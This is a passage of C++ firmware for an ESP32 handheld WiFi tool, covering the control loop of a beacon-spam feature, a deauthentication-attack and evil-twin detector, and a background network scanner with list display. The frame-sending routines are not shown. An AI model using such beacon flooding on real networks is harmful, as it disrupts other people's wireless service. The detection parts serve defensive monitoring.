          }
        }
      }
    }
    lastTouchCheck = millis();
  }
}

void exit() { // Mark 1.31
  spam = false;
  s_spamApUp = false;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  wifiRadioResetForMenu();
  wifiFeatureLog("BeaconSpammer", "exit");
}

void beaconSpamSetup() {
  if (!wifiHeapGuardOk("BeaconSpammer")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  spam = false;
  s_ssidIdx = 0;
  if (spamchannel < 1 || spamchannel > kMaxChannel) {
    spamchannel = 1;
  }
  spamUpdateNavLabels();
  featureClearContent(FEATURE_BG);

  float currentBatteryVoltage = readBatteryVoltage();
  drawStatusBar(currentBatteryVoltage, true, true);
  redrawTouchButtonBar();

  setupTouchscreen();

  spamDrawIdleHint();

  tft.fillRect(0, 20, 120, 16, DARK_GRAY);
  tft.fillRect(120, 20, tft.width() - 120, 16, DARK_GRAY);

  lastSpamChannel = 0xFF;
  lastSpamState   = !spam;
  spamDrawToolbarStatus();

  // Reaudit 10: idle screen brings NO AP/promiscuous up. Radio
  // starts only on Start (spamStartRadio) and stops on Stop/exit.
  s_spamApUp = false;

#if HAS_PCF8574_BUTTONS
  pcf.pinMode(BTN_UP, INPUT_PULLUP);
  pcf.pinMode(BTN_DOWN, INPUT_PULLUP);
  pcf.pinMode(BTN_LEFT, INPUT_PULLUP);
  pcf.pinMode(BTN_RIGHT, INPUT_PULLUP);
#endif

  uiDrawn = false;
  runUI();
  redrawTouchButtonBar();
}

void beaconSpamLoop() {

  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    spam = false;
    s_spamApUp = false;
    wifiRadioResetForMenu(); // Mark 1.30 teardown
    feature_exit_requested = true;
    return;
  }

  runUI();
  updateStatusBar();
  spamRedrawChrome();

  btnLeftPress = isButtonPressed(BTN_LEFT);
  btnRightPress = isButtonPressed(BTN_RIGHT);
  btnSelectPress = isButtonPressed(BTN_UP);
  btnDownPress = isButtonPressed(BTN_DOWN);

  delay(10);

  if (btnLeftPress) {
    handleLeftButton();
    delay(200);
  }
  if (btnRightPress) {
    handleRightButton();
    delay(200);
  }
  if (btnDownPress) {
    // Random flood mode (same as toolbar nuke).
    spam = false;
    lastSpamState = false;
    spamDrawToolbarStatus();
    spamUpdateNavLabels();
    beaconSpam();
    // Mark 1.22: bounded wait for lift (was unbounded busy loop).
    waitTouchLift();
    delay(150);
    spamClearBody();
    spamDrawIdleHint();
    spamUpdateNavLabels();
    spamDrawToolbarStatus();
  }
  if (btnSelectPress) {
    const bool wasRunning = spam;
    handleSelectButton();
    delay(200);
    if (!wasRunning && spam) {
      if (spamStartRadio()) { // reaudit 10 AP on Start only
        spamClearBody();
        output();
      } else {
        spam = false; // error box stays (reaudit 25), no clear/output
      }
      spamUpdateNavLabels();
    } else if (wasRunning && !spam) {
      spamStopRadio(); // reaudit 10 idle = radio down
      spamClearBody();
      spamDrawIdleHint();
      spamUpdateNavLabels();
    }
  }

  if (lastSpamChannel != spamchannel || lastSpamState != spam) {
    spamDrawToolbarStatus();
    if (lastSpamState != spam) {
      spamUpdateNavLabels();
    }
    lastSpamChannel = spamchannel;
    lastSpamState   = spam;
  }

  // Keep transmitting while enabled — do not require holding UP.
  if (spam) {
    if (feature_exit_requested || featureExitButtonPressed()) {
      spam = false;
      return;
    }
    spammer();
  }
}
}

namespace DeauthDetect {

#define LINE_HEIGHT 12
static constexpr int DEAUTH_TERM_CAPACITY = 24;

static int deauthVisibleLines() {
  return min(DEAUTH_TERM_CAPACITY, wifiMaxLinesInZone(45, LINE_HEIGHT));
}

#define MAX_NETWORKS MORTALDIV_MAX_WIFI_NETWORKS
#define MAX_CHANNELS 14
#define MAX_SSID_LENGTH 8

#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

bool stopScan = false;
bool exitMode = false;

String terminalBuffer[DEAUTH_TERM_CAPACITY];
uint16_t colorBuffer[DEAUTH_TERM_CAPACITY];
int lineIndex = 0;

int deauth[MAX_NETWORKS] = {0};
String ssidLists[MAX_NETWORKS];
uint8_t macList[MAX_NETWORKS][6];

static volatile bool deauthAlertPending = false;
static volatile int deauthAlertIndex = -1;

enum class DeauthPhase : uint8_t { Listen, Scanning };
static DeauthPhase s_phase = DeauthPhase::Scanning;
static bool s_asyncScanActive = false;
static bool s_scanBannerShown = false;
static unsigned long s_listenUntilMs = 0;
static int s_knownNetworkCount = 0;

static int iconX[ICON_NUM] = {210, 10};
static int iconY = STATUS_BAR_Y_OFFSET;
static const unsigned char* icons[ICON_NUM] = {
  bitmap_icon_power,
  bitmap_icon_go_back
};

void scrollTerminal() {
  const int cap = deauthVisibleLines();
  for (int i = 0; i < cap - 1; i++) {
    terminalBuffer[i] = terminalBuffer[i + 1];
    colorBuffer[i] = colorBuffer[i + 1];
  }
}

void displayPrint(String text, uint16_t color, bool extraSpace = false) {
  if (!feature_active || exitMode) {
    return;
  }

  const int cap = deauthVisibleLines();
  if (lineIndex >= cap - 1) {
    scrollTerminal();
    lineIndex = cap - 1;
  }

  terminalBuffer[lineIndex] = text;
  colorBuffer[lineIndex] = color;
  lineIndex++;

  if (extraSpace && lineIndex < cap) {
    terminalBuffer[lineIndex] = "";
    colorBuffer[lineIndex] = UI_TEXT;
    lineIndex++;
  }

  const int bodyBottom = wifiContentBottom();
  for (int i = 0; i < lineIndex; i++) {
    int yPos = i * LINE_HEIGHT + 45;
    if (yPos + LINE_HEIGHT > bodyBottom) {
      break;
    }
    tft.drawFastHLine(0, 19, tft.width(), UI_LINE);
    tft.fillRect(5, yPos, tft.width() - 10, LINE_HEIGHT, TFT_BLACK);
    tft.setTextColor(colorBuffer[i], FEATURE_BG);
    tft.setCursor(5, yPos);
    tft.print(terminalBuffer[i]);
  }
}

void checkButtonPress() {
  if (!isButtonPressed(BTN_UP)) {
    return;
  }
  delay(200);
  if (!stopScan) {
    stopScan = true;
    displayPrint("[!] Scanning Stopped", UI_WARN, true);
    displayPrint("[!] Press [Select] to Exit", UI_WARN, false);
  } else {
    exitMode = true;
  }
}

void snifferCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!feature_active || stopScan || exitMode) return;

  wifi_promiscuous_pkt_t* packet = (wifi_promiscuous_pkt_t*) buf;
  if (!packet || !packet->payload) {
    return;
  }
  if (packet->rx_ctrl.sig_len < 16) return; // Mark 1.31 need addr2 at +10..15
  uint8_t* payload = packet->payload;

  if (type == WIFI_PKT_MGMT) {
    uint8_t frameType = payload[0];

    if (frameType == 0xC0) {
      uint8_t senderMAC[6];
      memcpy(senderMAC, payload + 10, 6);

      for (int i = 0; i < MAX_NETWORKS; i++) {
        if (memcmp(senderMAC, macList[i], 6) == 0) {
          deauth[i]++;
          deauthAlertIndex = i;
          deauthAlertPending = true;
          break;
        }
      }
    }
  }
}

static void deauthFlushPendingAlert() {
  if (!deauthAlertPending) {
    return;
  }
  deauthAlertPending = false;
  const int i = deauthAlertIndex;
  if (i >= 0 && i < MAX_NETWORKS) {
    displayPrint("[!] Deauth Attack on: " + ssidLists[i], UI_WARN, true);
  }
}

static void deauthPopulateScanResults(int n) {
  s_knownNetworkCount = min(n, MAX_NETWORKS);
  for (int i = 0; i < s_knownNetworkCount; i++) {
    String fullSSID = WiFi.SSID(i);
    ssidLists[i] = fullSSID.substring(0, MAX_SSID_LENGTH);
    const uint8_t* bssid = WiFi.BSSID(i);
    if (bssid) {
      memcpy(macList[i], bssid, 6);
    } else {
      memset(macList[i], 0, 6);
    }

    displayPrint("[+] " + ssidLists[i] + (fullSSID.length() > MAX_SSID_LENGTH ? "..." : "") +
                 " | CH: " + String(WiFi.channel(i)) +
                 " | RSSI: " + String(WiFi.RSSI(i)), FEATURE_TEXT);
    if (exitMode || stopScan) {
      break;
    }
  }
}

void analyzeNetworks(int n) {
  if (n > MAX_NETWORKS) n = MAX_NETWORKS; // Mark 1.31 was OOB past 50-entry arrays
  if (n < 0) n = 0;
  displayPrint("[*] Checking for Suspicious Networks", UI_TEXT, true);

  for (int i = 0; i < n; i++) {
    if (exitMode) {
      return;
    }

    bool isDuplicate = false;
    bool isHidden = (ssidLists[i] == "");
    bool isWeirdChannel = WiFi.channel(i) > 13;

    for (int j = 0; j < n; j++) {
      if (i != j && ssidLists[i] == ssidLists[j] && memcmp(macList[i], macList[j], 6) != 0) {
        isDuplicate = true;
        break;
      }
    }

    if (isHidden) {
      displayPrint("[!] Hidden SSID Detected!", UI_WARN, true);
    }
    if (isDuplicate) {
      displayPrint("[!] Evil Twin: " + ssidLists[i], UI_WARN, true);
    }
    if (isWeirdChannel) {
      displayPrint("[!] Non-Standard Channel: " + String(WiFi.channel(i)), UI_WARN, true);
    }

    if (deauth[i] > 5) {
      displayPrint("[!!!] DEAUTH on " + ssidLists[i].substring(0,12) + " x" + String(deauth[i]), UI_WARN, true);
    }
  }
}

static void deauthBeginListen() {
  wifiPromiscuousFilterRestoreAll(); // Mark 1.33 undo Karma MGMT-only filter
  esp_wifi_set_promiscuous_rx_cb(snifferCallback);
  esp_wifi_set_promiscuous(true);
  s_phase = DeauthPhase::Listen;
  s_listenUntilMs = millis() + 5000;
}

static void deauthAbortAsyncScan() {
  if (s_asyncScanActive) {
    (void)esp_wifi_scan_stop();
    WiFi.scanDelete();
    s_asyncScanActive = false;
  }
}

static void deauthStepScan() {
  if (stopScan) {
    deauthBeginListen();
    return;
  }

  if (!s_scanBannerShown) {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    WiFi.scanDelete();
    displayPrint("[*] Scanning WiFi networks", UI_TEXT, true);
    s_scanBannerShown = true;
  }

  if (!s_asyncScanActive) {
    wifiApplyStaRadioProfile(); // Mark 1.34 dual-band ax scan
    const uint32_t dwell = wifiStaScanMsPerChannel();
    const int ret = WiFi.scanNetworks(true, true, false, dwell);
    if (ret == WIFI_SCAN_RUNNING) {
      s_asyncScanActive = true;
      return;
    }
    if (ret < 0) {
      s_scanBannerShown = false;
      deauthBeginListen();
      return;
    }
    wifiPublishScanCount(ret); // Mark 1.34 header count
    deauthPopulateScanResults(ret);
    if (!stopScan && ret > 0) {
      analyzeNetworks(ret);
    }
    s_scanBannerShown = false;
    deauthBeginListen();
    return;
  }

  const int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    if (feature_exit_requested || featureExitButtonPressed()) {
      exitMode = true;
      deauthAbortAsyncScan();
    }
    return;
  }

  s_asyncScanActive = false;
  if (n < 0) {
    s_scanBannerShown = false;
    deauthBeginListen();
    return;
  }

  wifiPublishScanCount(n); // Mark 1.34 header count
  deauthPopulateScanResults(n);
  if (!stopScan && n > 0) {
    analyzeNetworks(n);
  }
  s_scanBannerShown = false;
  deauthBeginListen();
}

static void deauthStepListen() {
  if (!stopScan && millis() >= s_listenUntilMs) {
    s_phase = DeauthPhase::Scanning;
    s_scanBannerShown = false;
  }
}

static void deauthTeardown() {
  deauthAbortAsyncScan();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.scanDelete();
  WiFi.disconnect();
  stopScan = false;
  exitMode = false;
  lineIndex = 0;
  s_phase = DeauthPhase::Scanning;
  s_asyncScanActive = false;
  s_scanBannerShown = false;
  s_knownNetworkCount = 0;
  deauthAlertPending = false;
  deauthAlertIndex = -1;
}

static bool uiDrawn = false;

void runUI() {

    tft.drawFastHLine(0, 19, tft.width(), UI_LINE);

    static const unsigned char* icons[ICON_NUM] = {
        bitmap_icon_start,
        bitmap_icon_go_back
    };

    if (!uiDrawn) {
        tft.setTextFont(1);
        tft.fillRect(0, 20, 140, 16, DARK_GRAY);
        tft.setTextColor(UI_TEXT, DARK_GRAY);
        tft.setTextSize(1);
        tft.setCursor(35, 24);
        tft.print("Scanning WiFi");

        tft.drawFastHLine(0, 19, tft.width(), UI_LINE);
        tft.fillRect(140, STATUS_BAR_Y_OFFSET, SCREEN_WIDTH - 140, STATUS_BAR_HEIGHT, DARK_GRAY);

        for (int i = 0; i < ICON_NUM; i++) {
            if (icons[i] != NULL) {
                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, UI_ICON);
            }
        }
        tft.drawFastHLine(0, STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT, SCREEN_WIDTH, UI_LINE);
        uiDrawn = true;
    }

    static unsigned long lastAnimationTime = 0;
    static int animationState = 0;
    static int activeIcon = -1;

    if (animationState > 0 && millis() - lastAnimationTime >= 150) {
        if (animationState == 1) {
            tft.drawBitmap(iconX[activeIcon], iconY, icons[activeIcon], ICON_SIZE, ICON_SIZE, UI_ICON);
            animationState = 2;

            switch (activeIcon) {
                case 0:
                    displayPrint("[!] Scanning Stopped", UI_WARN, true);
                    displayPrint("[!] Press [Select] to Exit", UI_WARN, false);
                    stopScan = true;
                    animationState = 0;
                    activeIcon = -1;
                    break;
            }
        } else if (animationState == 2) {
            animationState = 0;
            activeIcon = -1;
        }
        lastAnimationTime = millis();
    }

    static unsigned long lastTouchCheck = 0;
    const unsigned long touchCheckInterval = 50;

    if (millis() - lastTouchCheck >= touchCheckInterval) {
        int x, y;
        if (feature_active && readTouchXY(x, y)) {
            if (y > STATUS_BAR_Y_OFFSET && y < STATUS_BAR_Y_OFFSET + STATUS_BAR_HEIGHT) {
                for (int i = 0; i < ICON_NUM; i++) {
                    if (x > iconX[i] && x < iconX[i] + ICON_SIZE) {
                        if (icons[i] != NULL && animationState == 0) {

                            if (i == 1) {
                                displayPrint("[!] Scanning Stopped", UI_WARN, true);
                                stopScan = true;
                                exitMode = true;
                            } else {

                                tft.drawBitmap(iconX[i], iconY, icons[i], ICON_SIZE, ICON_SIZE, TFT_BLACK);
                                animationState = 1;
                                activeIcon = i;
                                lastAnimationTime = millis();
                            }
                        }
                        break;
                    }
                }
            }
        }
        lastTouchCheck = millis();
    }
}

void exit() { // Mark 1.31
  deauthTeardown();
  wifiRadioResetForMenu();
  wifiFeatureLog("DeauthDetect", "exit");
}

void deauthdetectSetup() {
  if (!wifiHeapGuardOk("DeauthDetect")) { feature_exit_requested = true; return; }
  pauseBackgroundRadioTasks();
  setTouchButtonInputEnabled(true);
  setTouchNavLabels(nullptr, nullptr, "Exit", "Pause", nullptr);
  stopScan = false;
  exitMode = false;
  lineIndex = 0;
  uiDrawn = false;
  deauthAlertPending = false;
  deauthAlertIndex = -1;
  s_asyncScanActive = false;
  s_scanBannerShown = false;
  s_knownNetworkCount = 0;
  s_phase = DeauthPhase::Listen;
  s_listenUntilMs = millis() + 600;

  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  deauthAbortAsyncScan();

  memset(deauth, 0, sizeof(deauth));
  memset(macList, 0, sizeof(macList));
  for (int i = 0; i < DEAUTH_TERM_CAPACITY; i++) {
    terminalBuffer[i] = "";
    colorBuffer[i] = TFT_BLACK;
  }

  featureClearContent(FEATURE_BG);

  float currentBatteryVoltage = readBatteryVoltage();
  drawStatusBar(currentBatteryVoltage, true, true);
  redrawTouchButtonBar();

  WiFi.scanDelete();
  if (!wifiModeChecked(WIFI_STA, "DeauthDetect")) {
    wifiShowRadioError("Deauth Detect", "STA mode");
    delay(900);
    feature_exit_requested = true;
    return;
  }
  WiFi.disconnect();
  delay(100);

#if HAS_PCF8574_BUTTONS
  pcf.pinMode(BTN_UP, INPUT_PULLUP);
  pcf.pinMode(BTN_DOWN, INPUT_PULLUP);
  pcf.pinMode(BTN_LEFT, INPUT_PULLUP);
  pcf.pinMode(BTN_RIGHT, INPUT_PULLUP);
#endif

  setupTouchscreen();

  uiDrawn = false;
  runUI();
  displayPrint("[*] Starting deauth monitor", UI_TEXT, false);
  redrawTouchButtonBar();
}

void deauthdetectLoop() {

  if (feature_active && (isButtonPressed(BTN_SELECT) || featureExitButtonPressed())) {
    stopScan = true;
    exitMode = true;
  }

  checkButtonPress();
  runUI();
  deauthFlushPendingAlert();
  updateStatusBar();
  maintainTouchNavBar();
  tft.drawFastHLine(0, 19, tft.width(), UI_LINE);

  if (exitMode) {
    deauthTeardown();
    feature_exit_requested = true;
    return;
  }

  if (s_phase == DeauthPhase::Scanning) {
    deauthStepScan();
  } else {
    deauthStepListen();
  }

  delay(20);
}
}

namespace WifiScan {

#define TFT_WIDTH 240
#define TFT_HEIGHT 320

#define SCREEN_WIDTH  240
#define SCREENHEIGHT 320
#define STATUS_BAR_Y_OFFSET 20
#define STATUS_BAR_HEIGHT 16
#define ICON_SIZE 16
#define ICON_NUM 2

int currentIndex = 0;
int listStartIndex = 0;
bool isDetailView = false;
bool isScanning = false;
bool exitRequested = false;

/* bgHasResults/bgLastScanMs/s_lastWifiCount are file-scope above
 * (Mark 1.34 shared header count, published by every scan). */
static const uint32_t BG_SCAN_INTERVAL_MS = 30000; // Mark 1.34 was 45s (count looked dead)
static const uint32_t BG_BOOT_GRACE_MS = 2000; // sequential scheduler; brownout gate below still applies
static volatile bool bgScanRunning = false;
static uint32_t bgScanStartMs = 0; // Mark 1.34 stuck-scan timeout
static volatile bool fgWifiScanInProgress = false;
static uint32_t bgBootMs = 0;

static uint32_t s_bgNextMs = 0; // Mark 1.34 moved up: stop path reschedules
/** Stop an in-flight scan started by the background task only — never abort foreground/manual scans. */
static void stopBgWifiScanIfRunning() {
  if (fgWifiScanInProgress) return;
  if (!bgScanRunning && WiFi.scanComplete() != WIFI_SCAN_RUNNING) {
    wifiBgBandRestore();
    return;
  }
  /* Reaudit 30: non-blocking stop (was up to 2.5 s freeze on touch/
   * feature entry). scan_stop + scanDelete clears Arduino scan
   * state at once; the async-scan begin path retries its start, so
   * a driver still winding down cannot wedge the next feature. */
  (void)esp_wifi_scan_stop();
  WiFi.scanDelete();
  bgScanRunning = false;
  wifiBgBandRestore(); // reaudit 52
  // Mark 1.34: do not restart the instant a feature exits / user
  // touches; next background attempt in 5 s (gates still apply).
  s_bgNextMs = millis() + 5000;
}

/* Mark 1.27: cooperative background scan, loop task only. The Mark
 * 1.25 version ran in a 6144 B task on the single-core C5: it checked
 * !feature_active then called WiFi.mode()/disconnect()/scanNetworks()
 * while the UI task could enter a WiFi feature in between (check-then-
 * act race, two owners of the radio), and WiFi scan/event code on a
 * 6 KB stack is marginal. loop() only runs on the main menu (feature
 * loops block handleButtons), so ticking from loop() is inherently
 * main-menu-only and serialized with feature entry. Async scan only;
 * this never blocks the menu. */
void backgroundTick() {
  /* Sequential Auto Scan (Mark 1.0.0): WiFi -> BLE -> 15 s pause.
   * No idle/alternation gates: touching the UI or sitting in a
   * submenu must not stop Auto Scan. On completion WiFi mode is
   * turned OFF so its heap is freed before background BLE init
   * (resident STA + NimBLE init was the BLE-menu restart cause).
   * Header count is retained; the scan cache is not (manual WiFi
   * features rescan, which they already handle). */
  const uint32_t now = millis();
  if (bgBootMs == 0) bgBootMs = now;
  if (lowPowerBoot() || !settings().autoWifiScan || feature_active) {
    if (bgScanRunning) stopBgWifiScanIfRunning();
    return;
  }
  if (!bgScanRunning) {
    if ((now - bgBootMs) <= BG_BOOT_GRACE_MS) return;
    if (!autoScanWifiTurn()) return;
    if ((int32_t)(now - s_bgNextMs) < 0) return;
    if (heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL) < 20000u) {
      s_bgNextMs = now + 5000;
      autoScanWifiFinished(); // do not block the BLE half
      return;
    }
    if (!WiFi.mode(WIFI_STA)) { s_bgNextMs = now + 5000; autoScanWifiFinished(); return; }
    wifiApplyStaRadioProfile();
    WiFi.disconnect();
    WiFi.scanDelete();
    int ret = WiFi.scanNetworks(true, true, false, 110); // dual-band
    if (ret == WIFI_SCAN_FAILED) {
      WiFi.scanDelete(); delay(30);
      ret = WiFi.scanNetworks(true, true, false, 110);
    }
    bgScanRunning = (ret == WIFI_SCAN_RUNNING);
    bgScanStartMs = now;
    if (ret >= 0) {
      wifiPublishScanCount(ret);
      bgScanRunning = false;
      WiFi.scanDelete(); WiFi.disconnect(true); WiFi.mode(WIFI_OFF);
      wifiBgBandRestore();
      s_bgNextMs = now + 1000;
      autoScanWifiFinished();
    } else {
      s_bgNextMs = now + (bgScanRunning ? 250 : 2000);
      if (!bgScanRunning) autoScanWifiFinished();
    }
  } else {
    int n = WiFi.scanComplete();
    if (n >= 0) {
      wifiPublishScanCount(n);
      bgScanRunning = false;
      WiFi.scanDelete(); WiFi.disconnect(true); WiFi.mode(WIFI_OFF);
      wifiBgBandRestore();
      s_bgNextMs = now + 1000;
      autoScanWifiFinished();
    } else if (n == WIFI_SCAN_FAILED || now - bgScanStartMs > 25000u) {
      (void)esp_wifi_scan_stop();
      bgScanRunning = false; WiFi.scanDelete();
      WiFi.disconnect(true); WiFi.mode(WIFI_OFF);
      wifiBgBandRestore();
      s_bgNextMs = now + 5000;
      autoScanWifiFinished();
    } else {
      s_bgNextMs = now + 250;
    }
  }
}

bool bgRunning() { return bgScanRunning; }
void requestImmediate() {
  bgBootMs = millis() - BG_BOOT_GRACE_MS - 1;
  s_bgNextMs = 0;
}

void startBackgroundScanner() {
  // Mark 1.27: no task any more; loop() drives backgroundTick().
  if (bgBootMs == 0) bgBootMs = millis();
}

// Mark 1.28: feature entry must not fight a bg scan for the radio
// (pauseBackgroundRadioTasks only stopped GPS before -> scans failed).
void stopBackgroundScan() { stopBgWifiScanIfRunning(); }

int getLastCount() {
  // Mark 1.34: last known count from ANY completed scan (manual or
  // background), regardless of the Auto Scan setting -- a manual
  // WiFi Scanner run must move the header even with Auto Scan off,
  // and the count no longer blanks to 0 between background scans.
  return s_lastWifiCount;
}

bool wifiCacheValidForReuse() {
  // Mark 1.34: cache from any recent scan is reusable (was Auto
  // Scan only, so manual-scan results were thrown away); stale
  // cache (>120 s) is not, so lists never silently age forever.
  if (!bgHasResults || millis() - bgLastScanMs > 120000u) return false;
  return WiFi.scanComplete() > 0;
}

int staWifiScanSync() {
  pauseBackgroundRadioTasks();
  if (bgScanRunning) {
    stopBgWifiScanIfRunning();
  }
  WiFi.scanDelete();
  if (!wifiModeChecked(WIFI_STA, "staWifiScanSync")) {
    soundPlay(SoundFx::Error);
    return -1;
  }
  WiFi.disconnect();
  wifiApplyStaRadioProfile(); // Mark 1.34 dual-band ax scan
  delay(50);
  const uint32_t dwell = wifiStaScanMsPerChannel();
  fgWifiScanInProgress = true;
  int n = WiFi.scanNetworks(false, true, false, dwell);
  if (n < 0) { // Mark 1.31 one retry after radio reset of scan state
    WiFi.scanDelete(); delay(50);
    n = WiFi.scanNetworks(false, true, false, dwell);
  }
  fgWifiScanInProgress = false;
  wifiPublishScanCount(n); // Mark 1.34 header count (was never set here)
  soundPlay(n > 0 ? SoundFx::ScanDone : SoundFx::Error);  // Mark 1.27
  return n;
}

bool loadApListFromWifiCache(wifi_ap_record_t** ap_list, int* network_count,
                             int (*compare_ap)(const void*, const void*)) {
  if (!wifiCacheValidForReuse() || !ap_list || !network_count || !compare_ap) {
    return false;
  }
  int n = WiFi.scanComplete();
  if (n <= 0) return false;

  if (*ap_list) {
    free(*ap_list);
    *ap_list = nullptr;
  }
  if (n > 50) n = 50; // Mark 1.31 cap AP list
  *network_count = n;
  *ap_list = (wifi_ap_record_t*)malloc((size_t)n * sizeof(wifi_ap_record_t));
  if (!*ap_list) {
    *network_count = 0;
    return false;
  }
  for (int i = 0; i < n; i++) {
    wifi_ap_record_t ap_record = {};
    memcpy(ap_record.bssid, WiFi.BSSID(i), 6);
    strncpy((char*)ap_record.ssid, WiFi.SSID(i).c_str(), sizeof(ap_record.ssid));
    ap_record.ssid[sizeof(ap_record.ssid) - 1] = '\0';
    ap_record.rssi = WiFi.RSSI(i);
    ap_record.primary = WiFi.channel(i);
    ap_record.authmode = WiFi.encryptionType(i);
    (*ap_list)[i] = ap_record;
  }
  qsort(*ap_list, (size_t)n, sizeof(wifi_ap_record_t), compare_ap);
  return true;
}

unsigned long scan_StartTime = 0;
const unsigned long scanTimeout = 2000;
unsigned long lastButtonPress = 0;
const unsigned long debounceTime = 200;

#define MAX_SSID_LENGTH 10

// Deauther-like list geometry (bigger rows + paging + bottom tab bar).
static constexpr int LIST_HEADER_Y = 50;
static constexpr int LIST_FIRST_ROW_Y = LIST_HEADER_Y + 20;
static constexpr int LIST_ROW_H = 34;

static int wifiNetworksPerPage() {
  return max(1, (wifiListBottomY() - LIST_FIRST_ROW_Y) / LIST_ROW_H);
}

static void wifiScanClearBody() {
  wifiClearBody(TFT_BLACK);
}

static void wifiScanUpdateNavLabels() {
  if (!featureHasTouchNavBar()) {
    return;
  }
  if (isDetailView) {
    setTouchNavLabels("Scan", "Next", "Exit", "Prev", "Back");
  } else {
    setTouchNavLabels("Scan", "Next", "Exit", "Prev", "View");
  }
  redrawTouchButtonBar();
}

static int current_page = 0;

static bool uiDrawn = false;

static int iconX[ICON_NUM] = {220, 10};
static const unsigned char* icons[ICON_NUM] = {
  bitmap_icon_undo,
  bitmap_icon_go_back
};

static void drawButton(int x, int y, int w, int h, const char* label, bool highlight, bool disabled) {
  FeatureUI::ButtonStyle style = highlight ? FeatureUI::ButtonStyle::Primary
                                           : FeatureUI::ButtonStyle::Secondary;
  FeatureUI::drawButtonRect(x, y, w, h, label, style, false, disabled);
}

static void drawTabBar(const char* leftButton, bool leftDisabled,
                       const char* prevButton, bool prevDisabled,
                       const char* nextButton, bool nextDisabled) {
  if (featureHasTouchNavBar()) {
    wifiScanUpdateNavLabels();
    return;
  }
  tft.fillRect(0, 304, SCREEN_WIDTH, 16, FEATURE_BG);

  if (leftButton && leftButton[0]) drawButton(0,   304, 57, 16, leftButton, false, leftDisabled);
  if (prevButton && prevButton[0]) drawButton(117, 304, 57, 16, prevButton, false, prevDisabled);
  if (nextButton && nextButton[0]) drawButton(177, 304, 57, 16, nextButton, false, nextDisabled);
}

static int last_rendered_page = -1;
static int last_rendered_index = -1;

static void drawNetworkRow(int i, int y, bool isSel) {
  // Mark 1.21: two-line row. Line 1 = full SSID (no 11-char dot
  // truncation), line 2 = clear band tag so 2.4 vs 5 GHz is obvious.
  char buf[64];
  String fullSSID = WiFi.SSID(i);
  if (fullSSID.length() == 0) fullSSID = "<hidden>";
  if (fullSSID.length() > 30) fullSSID = fullSSID.substring(0, 30);

  const int rssi = WiFi.RSSI(i);
  const int ch = WiFi.channel(i);
  const int auth = WiFi.encryptionType(i);
  const char* enc = (auth == WIFI_AUTH_OPEN) ? "OPEN" : "WPA2";
  const char* band = (ch >= 32) ? "5GHz" : "2.4GHz";

  tft.fillRect(0, y, SCREEN_WIDTH, LIST_ROW_H, TFT_BLACK);
  tft.setTextFont(1);
  tft.setTextSize(1);

  tft.setCursor(2, y);
  tft.setTextColor(isSel ? ORANGE : FEATURE_BG);
  tft.print(isSel ? ">" : " ");

  snprintf(buf, sizeof(buf), "%02d: %s", i + 1, fullSSID.c_str());
  tft.setCursor(10, y);
  tft.setTextColor(isSel ? ORANGE : (auth == WIFI_AUTH_OPEN ? ORANGE : WHITE));
  tft.print(buf);

  snprintf(buf, sizeof(buf), "    %s Ch%d %d dBm %s", band, ch, rssi, enc);
  tft.setCursor(10, y + 10);
  tft.setTextColor(ch >= 32 ? GREEN : 0x03C0); // Mark 1.22: 5G bright, 2.4 dim green
  tft.print(buf);
}

void displayWiFiList(bool fullRedraw = false) {
  uiDrawn = false;
  int networkCount = WiFi.scanComplete();

  if (fullRedraw) {
    tft.drawFastHLine(0, 19, 240, UI_LINE);
    wifiScanClearBody();
    tft.setTextSize(1);
  }

  if (networkCount <= 0) {
    tft.setTextColor(GREEN);
    tft.setCursor(10, LIST_HEADER_Y);
    tft.println("No networks found.");
    tft.setCursor(10, LIST_HEADER_Y + 12);
    tft.println("Press Rescan.");
    drawTabBar("Rescan", false, "Prev", true, "Next", true);
    return;
  }

  // Clamp page in case network count changed.
  const int totalPages = (networkCount + wifiNetworksPerPage() - 1) / wifiNetworksPerPage();
  if (current_page < 0) current_page = 0;
  if (current_page > totalPages - 1) current_page = max(0, totalPages - 1);

  listStartIndex = current_page * wifiNetworksPerPage();

  const bool pageChanged = (current_page != last_rendered_page);
  const bool needFull = fullRedraw || pageChanged || (last_rendered_index < 0);

  if (needFull) {
    // Full redraw list (keeps UI consistent with Deauther).
    wifiScanClearBody();
    tft.setTextColor(GREEN);
    tft.setCursor(10, LIST_HEADER_Y);
    tft.println("Networks:");

    char page_buf[20];
    snprintf(page_buf, sizeof(page_buf), "Page %d/%d", current_page + 1, totalPages);
    tft.setCursor(180, LIST_HEADER_Y);
    tft.setTextColor(GREEN);
    tft.println(page_buf);

    int y = LIST_FIRST_ROW_Y;
    const int end_index = min(listStartIndex + wifiNetworksPerPage(), networkCount);
    for (int i = listStartIndex; i < end_index && y < wifiListBottomY(); i++) {
      drawNetworkRow(i, y, (i == currentIndex));
      y += LIST_ROW_H;
    }

    const bool prevDisabled = (current_page == 0);
    const bool nextDisabled = ((current_page + 1) * wifiNetworksPerPage() >= networkCount);
    drawTabBar("Rescan", false, "Prev", prevDisabled, "Next", nextDisabled);
    last_rendered_page = current_page;
    last_rendered_index = currentIndex;
    return;
  }

  // Incremental update: only redraw affected rows.
  if (last_rendered_index != currentIndex) {
    const int prev = last_rendered_index;
    const int now = currentIndex;

    if (prev >= listStartIndex && prev < listStartIndex + wifiNetworksPerPage()) {
      const int row = prev - listStartIndex;
      const int y = LIST_FIRST_ROW_Y + row * LIST_ROW_H;
      drawNetworkRow(prev, y, false);
    }
    if (now >= listStartIndex && now < listStartIndex + wifiNetworksPerPage()) {
      const int row = now - listStartIndex;
